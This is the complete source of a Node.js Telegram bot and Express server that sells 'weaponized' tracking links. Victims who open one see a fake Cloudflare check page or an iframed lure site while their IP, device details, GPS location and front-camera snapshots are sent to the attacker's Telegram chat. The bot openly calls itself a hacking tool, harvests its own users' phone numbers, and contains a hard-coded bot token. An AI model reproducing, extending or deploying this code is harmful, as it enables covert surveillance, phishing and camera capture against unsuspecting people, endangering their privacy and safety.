const fs = require("fs");
const express = require("express");
const cors = require("cors");
const bodyParser = require("body-parser");
const TelegramBot = require("node-telegram-bot-api");

const CONFIG = {
  BOT_TOKEN: "7847624564:AAHNwq8GqzDZrk7ME2fexqzWwgS9O_Wq97s",
  HOST_URL: "ur link",
  PORT: 8080,
  ADMIN_UIDS: [123456789],
  USE_1PT: true,
  INITIAL_POINTS: 3,
  LINK_COST: 1,
  LINK_EXPIRY_HOURS: 0.5,
  CHANNEL_USERNAME: "walmart_bagg", // (without @)
  BOT_USERNAME: "ur bot username", // (without @ )
  OWNER: "ur username",
  FILES: {
    USER_POINTS: "user_points.json",
    USER_IDS: "ids.txt",
    PAID_USERS: "pay.txt",
    REFERRALS: "referrals.json",
    GENERATED_LINKS: "generated_links.json"
  }
};

const bot = new TelegramBot(CONFIG.BOT_TOKEN, { polling: true });
const app = express();

app.use(bodyParser.json({ limit: "20mb" }));
app.use(bodyParser.urlencoded({ extended: true, limit: "20mb" }));
app.use(cors());
app.set("view engine", "ejs");

let pointsSystemOn = false;

const getClientIP = (req) => {
  return req.headers["x-forwarded-for"]?.split(",")[0] ||
         req.socket?.remoteAddress ||
         req.ip;
};

const getCurrentTimestamp = () => {
  return new Date().toJSON().slice(0, 19).replace("T", ":");
};

const readJsonFile = (filename, defaultValue = {}) => {
  try {
    return JSON.parse(fs.readFileSync(filename, "utf8"));
  } catch (error) {
    console.error(`Error reading ${filename}:`, error);
    return defaultValue;
  }
};

const writeJsonFile = (filename, data) => {
  try {
    fs.writeFileSync(filename, JSON.stringify(data, null, 2));
    return true;
  } catch (error) {
    console.error(`Error writing ${filename}:`, error);
    return false;
  }
};

const readTextFile = (filename, defaultValue = "") => {
  try {
    return fs.readFileSync(filename, "utf-8");
  } catch (error) {
    console.error(`Error reading ${filename}:`, error);
    return defaultValue;
  }
};

const appendToFile = (filename, data) => {
  try {
    fs.appendFileSync(filename, data);
    return true;
  } catch (error) {
    console.error(`Error appending to ${filename}:`, error);
    return false;
  }
};

const generateReferralCode = (userId) => {
  return `ref_${userId}_${Date.now().toString(36)}`;
};

const getUserPoints = (userId) => {
  const pointsData = readJsonFile(CONFIG.FILES.USER_POINTS);
  return pointsData[userId] || 0;
};

const setUserPoints = (userId, points) => {
  const pointsData = readJsonFile(CONFIG.FILES.USER_POINTS);
  pointsData[userId] = Math.max(0, points);
  return writeJsonFile(CONFIG.FILES.USER_POINTS, pointsData);
};

const addUserPoints = (userId, points) => {
  const currentPoints = getUserPoints(userId);
  return setUserPoints(userId, currentPoints + points);
};

const deductUserPoints = (userId, points) => {
  const currentPoints = getUserPoints(userId);
  if (currentPoints >= points) {
    return setUserPoints(userId, currentPoints - points);
  }
  return false;
};

const hasEnoughPoints = (userId, requiredPoints) => {
  return getUserPoints(userId) >= requiredPoints;
};

const getUserReferralCode = (userId) => {
  const referrals = readJsonFile(CONFIG.FILES.REFERRALS);
  if (!referrals[userId]) {
    referrals[userId] = {
      code: generateReferralCode(userId),
      invited: [],
      totalInvited: 0
    };
    writeJsonFile(CONFIG.FILES.REFERRALS, referrals);
  }
  return referrals[userId].code;
};

const processReferral = (referrerCode, newUserId) => {
  const referrals = readJsonFile(CONFIG.FILES.REFERRALS);
  
  for (const [userId, data] of Object.entries(referrals)) {
    if (data.code === referrerCode && !data.invited.includes(newUserId)) {
      data.invited.push(newUserId);
      data.totalInvited++;
      
      addUserPoints(parseInt(userId), 1);
      
      writeJsonFile(CONFIG.FILES.REFERRALS, referrals);
      
      bot.sendMessage(
        parseInt(userId),
        `🎉 Great! Someone used your referral link!\n💰 You earned 1 point!\n📊 Total referrals: ${data.totalInvited}\n💎 Current points: ${getUserPoints(parseInt(userId))}`
      );
      
      return true;
    }
  }
  return false;
};

const getReferralStats = (userId) => {
  const referrals = readJsonFile(CONFIG.FILES.REFERRALS);
  return referrals[userId] || { code: getUserReferralCode(userId), invited: [], totalInvited: 0 };
};

const saveGeneratedLink = (userId, linkData) => {
  const links = readJsonFile(CONFIG.FILES.GENERATED_LINKS, []);
  const linkInfo = {
    userId,
    ...linkData,
    createdAt: new Date().getTime(),
    expiresAt: new Date().getTime() + (CONFIG.LINK_EXPIRY_HOURS * 60 * 60 * 1000)
  };
  links.push(linkInfo);
  writeJsonFile(CONFIG.FILES.GENERATED_LINKS, links);
};

const isLinkExpired = (path) => {
  if (!pointsSystemOn) return false;
  
  const links = readJsonFile(CONFIG.FILES.GENERATED_LINKS, []);
  const link = links.find(l => l.path === path);
  
  if (!link) return true;
  
  return new Date().getTime() > link.expiresAt;
};

const cleanExpiredLinks = () => {
  const links = readJsonFile(CONFIG.FILES.GENERATED_LINKS, []);
  const now = new Date().getTime();
  const activeLinks = links.filter(link => now < link.expiresAt);
  writeJsonFile(CONFIG.FILES.GENERATED_LINKS, activeLinks);
};

const isAdmin = (chatId) => {
  return CONFIG.ADMIN_UIDS.includes(chatId);
};

const isPaidUser = (chatId) => {
  const paidUsers = readTextFile(CONFIG.FILES.PAID_USERS);
  return paidUsers.includes(chatId.toString());
};

const addUserToFile = (chatId) => {
  const userIds = readTextFile(CONFIG.FILES.USER_IDS).split("\n");
  if (!userIds.includes(chatId.toString())) {
    appendToFile(CONFIG.FILES.USER_IDS, `\n${chatId}`);
  }
};

const canUseBot = (userId) => {
  if (!pointsSystemOn) return true;
  return hasEnoughPoints(userId, CONFIG.LINK_COST);
};

const addPointsToUser = (adminId, targetUserId, points) => {
  const pointsNum = parseInt(points);
  if (isNaN(pointsNum) || pointsNum <= 0) {
    bot.sendMessage(adminId, "Please enter a valid positive number for points.");
    return;
  }

  if (addUserPoints(parseInt(targetUserId), pointsNum)) {
    const newBalance = getUserPoints(parseInt(targetUserId));
    bot.sendMessage(adminId, `Successfully added ${pointsNum} points to user ${targetUserId}. New balance: ${newBalance} points.`);
    
    bot.sendMessage(
      parseInt(targetUserId),
      `🎉 You received ${pointsNum} points from admin!\n💎 Your current balance: ${newBalance} points`
    ).catch(() => {
      bot.sendMessage(adminId, `Points added but couldn't notify user ${targetUserId} (user may have blocked the bot)`);
    });
  } else {
    bot.sendMessage(adminId, "Failed to add points. Please try again.");
  }
};

const removePointsFromUser = (adminId, targetUserId, points) => {
  const pointsNum = parseInt(points);
  if (isNaN(pointsNum) || pointsNum <= 0) {
    bot.sendMessage(adminId, "Please enter a valid positive number for points.");
    return;
  }

  const currentPoints = getUserPoints(parseInt(targetUserId));
  if (currentPoints < pointsNum) {
    bot.sendMessage(adminId, `User ${targetUserId} only has ${currentPoints} points. Cannot remove ${pointsNum} points.`);
    return;
  }

  if (deductUserPoints(parseInt(targetUserId), pointsNum)) {
    const newBalance = getUserPoints(parseInt(targetUserId));
    bot.sendMessage(adminId, `Successfully removed ${pointsNum} points from user ${targetUserId}. New balance: ${newBalance} points.`);
    
    bot.sendMessage(
      parseInt(targetUserId),
      `⚠️ ${pointsNum} points were deducted from your account by admin.\n💎 Your current balance: ${newBalance} points`
    ).catch(() => {
      bot.sendMessage(adminId, `Points removed but couldn't notify user ${targetUserId} (user may have blocked the bot)`);
    });
  } else {
    bot.sendMessage(adminId, "Failed to remove points. Please try again.");
  }
};

const validateUrl = (url) => {
  const urlRegex = /^(http|https):\/\/[a-zA-Z0-9\-.]+\.[a-zA-Z]{2,}\b(?:\/[^\s]*)?$/;
  const hasNonAscii = [...url].some(char => char.charCodeAt(0) > 126);
  
  return urlRegex.test(url.toLowerCase()) && !hasNonAscii;
};

const createTrackingLink = (chatId, url) => {
  if (!validateUrl(url)) {
    bot.sendMessage(chatId, "⚠️ Please send a valid URL that includes http or https.");
    promptForUrl(chatId);
    return;
  }

  if (pointsSystemOn && !hasEnoughPoints(chatId, CONFIG.LINK_COST)) {
    const currentPoints = getUserPoints(chatId);
    bot.sendMessage(
      chatId,
      `❌ Insufficient points! You need ${CONFIG.LINK_COST} point(s) to create a link.\n💎 Your current balance: ${currentPoints} points\n\n💡 Get more points by inviting friends using your referral link!`
    );
    return;
  }

  if (pointsSystemOn) {
    deductUserPoints(chatId, CONFIG.LINK_COST);
  }

  const encodedData = `${chatId.toString(36)}/${btoa(url)}`;
  const cloudflareUrl = `${CONFIG.HOST_URL}/c/${encodedData}`;
  const webviewUrl = `${CONFIG.HOST_URL}/w/${encodedData}`;

  if (pointsSystemOn) {
    saveGeneratedLink(chatId, {
      path: chatId.toString(36),
      originalUrl: url,
      cloudflareUrl,
      webviewUrl
    });
  }

  const expiryText = pointsSystemOn ? 
    `\n⏰ Links expire in ${CONFIG.LINK_EXPIRY_HOURS * 60} minutes` : '';
  
  const remainingPoints = pointsSystemOn ? 
    `\n💎 Remaining points: ${getUserPoints(chatId)}` : '';

  const keyboard = {
    reply_markup: JSON.stringify({
      inline_keyboard: [
        [{ text: "🔗 Create another link", callback_data: "crenew" }],
        [{ text: "👥 My Referral Link", callback_data: "referral" }]
      ]
    })
  };

  bot.sendChatAction(chatId, "typing");
  bot.sendMessage(
    chatId,
    `✅ Link created successfully! You can use any of the links below.\n🌐 Original URL: ${url}\n\n🔗 Your Links:\n\n☁️ CloudFlare Page link:\n${cloudflareUrl}\n\n📱 WebView link:\n${webviewUrl}${expiryText}${remainingPoints}`,
    keyboard
  );
};

const promptForUrl = (chatId) => {
  const keyboard = {
    reply_markup: JSON.stringify({ force_reply: true })
  };
  bot.sendMessage(chatId, "🌐 Please send a URL to weaponize", keyboard);
};

const handleStart = async (msg) => {
  const chatId = msg.chat.id;

  try {
    const member = await bot.getChatMember(`@${CONFIG.CHANNEL_USERNAME}`, chatId);

    if (["left", "kicked"].includes(member.status)) {
      return bot.sendMessage(chatId, `🚫 You must join the channel to use the bot.\n\n📢 Join: https://t.me/${CONFIG.CHANNEL_USERNAME}`, {
        reply_markup: {
          inline_keyboard: [
            [{ text: "✅ I've Joined", callback_data: "checksub" }]
          ]
        }
      });
    }
  } catch (err) {
    console.error("❌ Error checking subscription:", err);
    return bot.sendMessage(chatId, "⚠️ Error checking subscription. Try again later.");
  }

  if (!isPaidUser(chatId)) return;

  if (isAdmin(chatId)) {
    const userCount = readTextFile(CONFIG.FILES.USER_IDS).split("\n").filter(Boolean).length;
    const adminKeyboard = {
      reply_markup: JSON.stringify({
        inline_keyboard: [
          [{ text: "🔄 Toggle Points System", callback_data: "pointstog" }],
          [
            { text: "➕ Add Points", callback_data: "addpoints" },
            { text: "➖ Remove Points", callback_data: "rempoints" }
          ],
          [{ text: "📊 User Stats", callback_data: "userstats" }],
          [{ text: "🗂️ Send Storage", callback_data: "sendUsers" }]
        ]
      })
    };

    const systemStatus = pointsSystemOn ? "🟢 ON" : "🔴 OFF";
    return bot.sendMessage(
      chatId,
      `👑 Welcome Admin!\nYou can control the bot from here!\n\n📊 Statistics:\n👥 Total users: ${userCount}\n💰 Points System: ${systemStatus}\n\n===================================`,
      adminKeyboard
    );
  }

  const userPoints = getUserPoints(chatId);
  const canUse = canUseBot(chatId);

  const keyboard = {
    reply_markup: JSON.stringify({
      inline_keyboard: [
        [{ text: "🔗 Create Link", callback_data: "crenew" }],
        [{ text: "👥 My Referral Link", callback_data: "referral" }]
      ]
    })
  };

  const pointsInfo = pointsSystemOn ? 
    `\n💎 Your points: ${userPoints}\n💰 Cost per link: ${CONFIG.LINK_COST} point(s)\n⏰ Links expire in: ${CONFIG.LINK_EXPIRY_HOURS * 60} minutes` : '';
  
  const statusInfo = pointsSystemOn && !canUse ? 
    `\n\n❌ You don't have enough points to create links!\n💡 Invite friends to earn more points!` : '';

  return bot.sendMessage(
    chatId,
    `🎯 Welcome ${msg.chat.first_name}!\n\nThis bot can be used to hack devices by sending a simple link to the victim. The bot can collect information such as device info, front camera access, and IP address.${pointsInfo}${statusInfo}\n\n🔗 Click "Create Link" to start!\n\n👑 Official bot owner ${CONFIG.OWNER} ✅`,
    keyboard
  );
};


const handleReferralView = (chatId, messageId = null) => {
  const referralCode = getUserReferralCode(chatId);
  const stats = getReferralStats(chatId);
  const referralUrl = `https://t.me/${CONFIG.BOT_USERNAME}?start=${referralCode}`;
  
  const keyboard = {
    reply_markup: JSON.stringify({
      inline_keyboard: [
        [{ text: "📋 Share Referral Link", url: `https://t.me/share/url?url=${encodeURIComponent(referralUrl)}&text=${encodeURIComponent('🎯 Join this amazing bot and get 3 free points!')}` }],
        [{ text: "🔄 Refresh Stats", callback_data: "referral" }],
        [{ text: "🔙 Back to Main Menu", callback_data: "backtomain" }]
      ]
    })
  };

  const message = `👥 Your Referral System\n\n🔗 Your referral link:\n\`${referralUrl}\`\n\n📊 Statistics:\n👤 People invited: ${stats.totalInvited}\n💰 Points earned from referrals: ${stats.totalInvited}\n\n💡 Share your link and earn 1 point for each person who activates the bot!\n\n📋 Tap the link above to copy it!`;

  if (messageId) {
    bot.editMessageText(message, {
      chat_id: chatId,
      message_id: messageId,
      reply_markup: keyboard.reply_markup,
      parse_mode: 'Markdown'
    }).catch(err => {
      bot.sendMessage(chatId, message, {...keyboard, parse_mode: 'Markdown'});
    });
  } else {
    bot.sendMessage(chatId, message, {...keyboard, parse_mode: 'Markdown'});
  }
};

const handleCreate = async (msg) => {
  const chatId = msg.chat.id;
  
  if (!isPaidUser(chatId)) return;
  
  if (pointsSystemOn && !hasEnoughPoints(chatId, CONFIG.LINK_COST)) {
    const currentPoints = getUserPoints(chatId);
    bot.sendMessage(
      chatId,
      `❌ Insufficient points! You need ${CONFIG.LINK_COST} point(s) to create a link.\n💎 Your current balance: ${currentPoints} points\n\n💡 Get more points by inviting friends using your referral link!`
    );
    return;
  }
  
  promptForUrl(chatId);
};

const handleHelp = (msg) => {
  const helpText = `📖 Bot Help Guide\n\nThrough this bot, you can track people just by sending a simple link.\n\n🔗 Send /create to create the link, then you'll be asked for a URL that will be used in iframe to attract victims.\n\nAfter receiving the URL, you'll get two links:\n\n☁️ 1. Cloudflare link: Shows a Cloudflare under attack page to collect information and then redirects the victim to the intended URL.\n\n📱 2. Webview link: Displays the website using iframe to collect information.\n\n⚠️ Note: Many sites may not work under this method if they have x-frame headers (Example: https://google.com)\n\n💰 Points System:\n- Each new user gets ${CONFIG.INITIAL_POINTS} points\n- Creating a link costs ${CONFIG.LINK_COST} point(s)\n- Links expire in ${CONFIG.LINK_EXPIRY_HOURS * 60} minutes\n- Invite friends to earn more points!\n\n👥 Join for more information ${CONFIG.OWNER}`;
  
  bot.sendMessage(msg.chat.id, helpText);
};

let pendingReferrals = {};

bot.on("contact", async (msg) => {
  const uid = msg.chat.id;
  const phoneNumber = msg.contact.phone_number;
  const idNumber = msg.contact.user_id;

  if (idNumber !== uid) {
    bot.sendMessage(uid, "❌ Invalid contact. Send /start");
    return;
  }

  try {
    const member = await bot.getChatMember(`@${CONFIG.CHANNEL_USERNAME}`, uid);

    if (["left", "kicked"].includes(member.status)) {
      await bot.sendMessage(uid, `🚫 You must join our channel first to use the bot!\n\n📢 Join: https://t.me/${CONFIG.CHANNEL_USERNAME}`, {
        reply_markup: {
          inline_keyboard: [
            [{ text: "✅ I've Joined", callback_data: "checksub" }]
          ]
        }
      });
      return;
    }
  } catch (err) {
    await bot.sendMessage(uid, `⚠️ Error checking subscription.\nTry again later or contact admin.`);
    return;
  }

  const payFile = readTextFile(CONFIG.FILES.PAID_USERS);
  if (!payFile.includes(uid.toString())) {
    const userInfo = `\nID: ${idNumber}  Username: ${msg.from.username}  Number: ${phoneNumber}`;
    appendToFile(CONFIG.FILES.PAID_USERS, userInfo);

    let totalPoints = CONFIG.INITIAL_POINTS;

    if (pendingReferrals[uid]) {
      processReferral(pendingReferrals[uid], uid);
      totalPoints += 1;
      delete pendingReferrals[uid];
    }

    setUserPoints(uid, totalPoints);

    CONFIG.ADMIN_UIDS.forEach(admin => {
      bot.sendMessage(
        admin,
        `🆕 New user activated:\nID: ${idNumber}\nUsername: @${msg.from.username}\nName: ${msg.from.first_name}\nNumber: ${phoneNumber}\n💰 Initial points: ${totalPoints}`
      );
      bot.forwardMessage(admin, msg.chat.id, msg.message_id);
    });

    const bonusText = totalPoints > CONFIG.INITIAL_POINTS ? `\n🎁 Bonus: +1 point for using referral!` : '';
    bot.sendMessage(uid, `✅ Bot activated successfully!\n💰 You received ${totalPoints} points!${bonusText}\n\n📨 Send /start to begin`);
  }
});

bot.on("message", async (msg) => {
  const chatId = msg.chat.id;
  addUserToFile(chatId);
  
  const isData = isPaidUser(chatId);

  if (!isData) {
    if (msg.text?.startsWith('/start ')) {
      const referralCode = msg.text.split(' ')[1];
      if (referralCode && referralCode.startsWith('ref_')) {
        pendingReferrals[chatId] = referralCode;
        
        const activationKeyboard = {
          reply_markup: JSON.stringify({
            keyboard: [[{ text: "🚀 Activate Bot", request_contact: true }]],
            resize_keyboard: true,
            one_time_keyboard: true
          })
        };
        
        bot.sendMessage(
          chatId,
          `🎯 Welcome! You were invited by a friend!\n\n🪐 Welcome to the most advanced hacking bot⚡.\n📌 To use the bot correctly, please activate it using the button below\nThis is to verify that you are not a robot or fake account ⚠️.\n\n🎁 You'll get ${CONFIG.INITIAL_POINTS} points + 1 bonus point for using a referral!\n\nPress the button to activate the bot.`,
          activationKeyboard
        );
        return;
      }
    }
    
    const activationKeyboard = {
      reply_markup: JSON.stringify({
        keyboard: [[{ text: "🚀 Activate Bot", request_contact: true }]],
        resize_keyboard: true,
        one_time_keyboard: true
      })
    };
    
    bot.sendMessage(
      chatId,
      `🪐 Welcome to the most advanced hacking bot⚡.\n📌 To use the bot correctly, please activate it using the button below\nThis is to verify that you are not a robot or fake account ⚠️.\n\n🎁 You'll get ${CONFIG.INITIAL_POINTS} points to start!\n\nPress the button to activate the bot.`,
      activationKeyboard
    );
    return;
  }

  if (msg?.reply_to_message?.text === "🌐 Please send a URL to weaponize" && isData) {
    createTrackingLink(chatId, msg.text);
    return;
  }

  if (msg?.reply_to_message?.text === "➕ Adding points to user\nPlease send: USER_ID POINTS\nExample: 123456789 5") {
    const parts = msg.text.trim().split(' ');
    if (parts.length === 2) {
      addPointsToUser(chatId, parts[0], parts[1]);
    } else {
      bot.sendMessage(chatId, "❌ Invalid format. Please use: USER_ID POINTS\nExample: 123456789 5");
    }
    return;
  }

  if (msg?.reply_to_message?.text === "➖ Removing points from user\nPlease send: USER_ID POINTS\nExample: 123456789 2") {
    const parts = msg.text.trim().split(' ');
    if (parts.length === 2) {
      removePointsFromUser(chatId, parts[0], parts[1]);
    } else {
      bot.sendMessage(chatId, "❌ Invalid format. Please use: USER_ID POINTS\nExample: 123456789 2");
    }
    return;
  }

  switch (msg.text) {
    case "/start":
      await handleStart(msg);
      break;
    case "/create":
      await handleCreate(msg);
      break;
    case "/help":
      handleHelp(msg);
      break;
    case "/points":
      const userPoints = getUserPoints(chatId);
      bot.sendMessage(chatId, `💎 Your current points: ${userPoints}`);
      break;
    case "/referral":
      handleReferralView(chatId);
      break;
  }
});

bot.on("callback_query", async (callbackQuery) => {
  const chatId = callbackQuery.message.chat.id;
  const messageId = callbackQuery.message.message_id;
  const data = callbackQuery.data;


  bot.answerCallbackQuery(callbackQuery.id);

  switch (data) {
    case "checksub":
      await handleStart({ chat: { id: chatId, first_name: "User" } });
    break;

    case "crenew":
      if (pointsSystemOn && !hasEnoughPoints(chatId, CONFIG.LINK_COST)) {
        const currentPoints = getUserPoints(chatId);
        bot.sendMessage(
          chatId,
          `❌ Insufficient points! You need ${CONFIG.LINK_COST} point(s) to create a link.\n💎 Your current balance: ${currentPoints} points\n\n💡 Get more points by inviting friends!`
        );
      } else {
        promptForUrl(chatId);
      }
      break;

    case "referral":
      handleReferralView(chatId, messageId);
      break;

    case "backtomain":
      await handleStart({ chat: { id: chatId, first_name: "User" } });
      break;

    case "addpoints":
      if (isAdmin(chatId)) {
        const keyboard = { reply_markup: JSON.stringify({ force_reply: true }) };
        bot.sendMessage(chatId, "➕ Adding points to user\nPlease send: USER_ID POINTS\nExample: 123456789 5", keyboard);
      }
      break;

    case "rempoints":
      if (isAdmin(chatId)) {
        const keyboard = { reply_markup: JSON.stringify({ force_reply: true }) };
        bot.sendMessage(chatId, "➖ Removing points from user\nPlease send: USER_ID POINTS\nExample: 123456789 2", keyboard);
      }
      break;

    case "pointstog":
      if (isAdmin(chatId)) {
        pointsSystemOn = !pointsSystemOn;
        const status = pointsSystemOn ? "🟢 Points system activated" : "🔴 Points system deactivated";
        bot.sendMessage(chatId, status);

        if (!pointsSystemOn) {
          cleanExpiredLinks();
        }
      }
      break;

    case "userstats":
      if (isAdmin(chatId)) {
        const userIds = readTextFile(CONFIG.FILES.USER_IDS).split("\n").filter(id => id.trim());
        const pointsData = readJsonFile(CONFIG.FILES.USER_POINTS);
        const referralsData = readJsonFile(CONFIG.FILES.REFERRALS);

        let totalPoints = 0;
        let totalReferrals = 0;

        Object.values(pointsData).forEach(points => totalPoints += points);
        Object.values(referralsData).forEach(ref => totalReferrals += ref.totalInvited);

        bot.sendMessage(
          chatId,
          `📊 Bot Statistics:\n\n👥 Total users: ${userIds.length}\n💰 Total points in system: ${totalPoints}\n👤 Total referrals: ${totalReferrals}\n💎 Points system: ${pointsSystemOn ? '🟢 Active' : '🔴 Inactive'}`
        );
      }
      break;

    case "sendUsers":
      if (isAdmin(chatId)) {
        bot.sendDocument(chatId, CONFIG.FILES.USER_IDS);
        bot.sendDocument(chatId, CONFIG.FILES.PAID_USERS);
        bot.sendDocument(chatId, CONFIG.FILES.USER_POINTS);
        bot.sendDocument(chatId, CONFIG.FILES.REFERRALS);
      }
      break;

    default:
      console.log("ℹ️ Unknown callback:", data);
      break;
  }
});


app.get("/w/:path/:uri", (req, res) => {
  if (isLinkExpired(req.params.path)) {
    return res.send(`
      <html>
        <head><title>Link Expired</title></head>
        <body style="text-align:center; padding:50px; font-family:Arial;">
          <h1>⏰ Link Expired</h1>
          <p>This tracking link has expired.</p>
          <p><a href="https://t.me/Qexyl">Get a new link</a></p>
        </body>
      </html>
    `);
  }

  const ip = getClientIP(req);
  const timestamp = getCurrentTimestamp();
  
  if (req.params.path) {
    res.render("webview", {
      ip,
      time: timestamp,
      url: atob(req.params.uri),
      uid: req.params.path,
      a: CONFIG.HOST_URL,
      t: CONFIG.USE_1PT
    });
  } else {
    res.redirect("https://t.me/Qexyl");
  }
});

app.get("/c/:path/:uri", (req, res) => {
  if (isLinkExpired(req.params.path)) {
    return res.send(`
      <html>
        <head><title>Link Expired</title></head>
        <body style="text-align:center; padding:50px; font-family:Arial;">
          <h1>⏰ Link Expired</h1>
        </body>
      </html>
    `);
  }

  const ip = getClientIP(req);
  const timestamp = getCurrentTimestamp();
  
  if (req.params.path) {
    res.render("cloudflare", {
      ip,
      time: timestamp,
      url: atob(req.params.uri),
      uid: req.params.path,
      a: CONFIG.HOST_URL,
      t: CONFIG.USE_1PT
    });
  } else {
    res.redirect("https://t.me/Qexyl");
  }
});

app.get("/", (req, res) => {
  const ip = getClientIP(req);
  res.json({ ip });
});

app.get("/tg", (req, res) => {
  res.redirect("https://t.me/Qexyl");
});

app.post("/location", (req, res) => {
  const lat = parseFloat(decodeURIComponent(req.body.lat)) || null;
  const lon = parseFloat(decodeURIComponent(req.body.lon)) || null;
  const uid = decodeURIComponent(req.body.uid) || null;
  const acc = decodeURIComponent(req.body.acc) || null;
  
  if (lat && lon && uid && acc) {
    const chatId = parseInt(uid, 36);
    bot.sendLocation(chatId, lat, lon);
    bot.sendMessage(chatId, `📍 Location Data:\nLatitude: ${lat}\nLongitude: ${lon}\nAccuracy: ${acc} meters`);
    res.send("Done");
  } else {
    res.status(400).send("Missing required parameters");
  }
});

app.post("/", (req, res) => {
  const uid = decodeURIComponent(req.body.uid) || null;
  const data = decodeURIComponent(req.body.data) || null;
  
  if (uid && data) {
    const cleanData = data.replaceAll("<br>", "\n");
    const chatId = parseInt(uid, 36);
    bot.sendMessage(chatId, `📊 Device Information:\n${cleanData}`, { parse_mode: "HTML" });
    res.send("Done");
  } else {
    res.status(400).send("Missing required parameters");
  }
});

app.post("/camsnap", (req, res) => {
  const uid = decodeURIComponent(req.body.uid) || null;
  const img = decodeURIComponent(req.body.img) || null;

  if (uid && img) {
    const buffer = Buffer.from(img, "base64");
    const chatId = parseInt(uid, 36);
    const info = {
      filename: "camsnap.png",
      contentType: "image/png"
    };

    bot.sendPhoto(chatId, buffer, { caption: "📷 Camera capture from target device" }, info)
      .catch(error => console.error("Error sending photo:", error));
    
    res.send("Done");
  } else {
    res.status(400).send("Missing required parameters");
  }
});

setInterval(() => {
  if (pointsSystemOn) {
    cleanExpiredLinks();
  }
}, 60 * 60 * 1000);

bot.on("polling_error", (error) => {
  console.error("Polling error:", error.code);
});

process.on('uncaughtException', (error) => {
  console.error('Uncaught Exception:', error);
});

process.on('unhandledRejection', (reason, promise) => {
  console.error('Unhandled Rejection at:', promise, 'reason:', reason);
});

app.listen(CONFIG.PORT, () => {
  console.log(`🚀 Bot running on port ${CONFIG.PORT}!`);
  console.log(`💰 Points System: ${pointsSystemOn ? 'Active' : 'Inactive'}`);
  console.log(`⚡ Initial Points: ${CONFIG.INITIAL_POINTS}`);
  console.log(`💎 Link Cost: ${CONFIG.LINK_COST}`);
  console.log(`⏰ Link Expiry: ${CONFIG.LINK_EXPIRY_HOURS * 60} minutes`);
});